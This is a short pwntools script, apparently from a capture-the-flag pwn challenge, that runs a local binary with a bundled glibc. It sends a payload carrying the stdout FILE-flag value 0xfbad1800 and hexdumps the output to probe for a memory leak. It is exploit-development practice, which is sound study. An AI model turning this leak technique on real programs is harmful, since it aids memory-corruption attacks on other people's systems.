from pwn import *

elf = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/the_emptiness_machine', checksec=False)
libc = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/libc.so.6', checksec=False)

loader = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/ld-linux-x86-64.so.2'
libc_dir = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc'

p = process([loader, '--library-path', libc_dir, elf.path], level='error')
p.recvuntil(b": ")

fl = 0xfbad1800
payload = p32(fl) + p32(0) + p64(0)*3 # 32 bytes
p.sendline(payload)

data = p.recvrepeat(1.5)
print("Total data received len:", len(data))
print("Data sample:")
print(hexdump(data[:128]))

if len(data) > 175:
    print("Extra bytes beyond 175:")
    print(hexdump(data[175:]))

p.close()
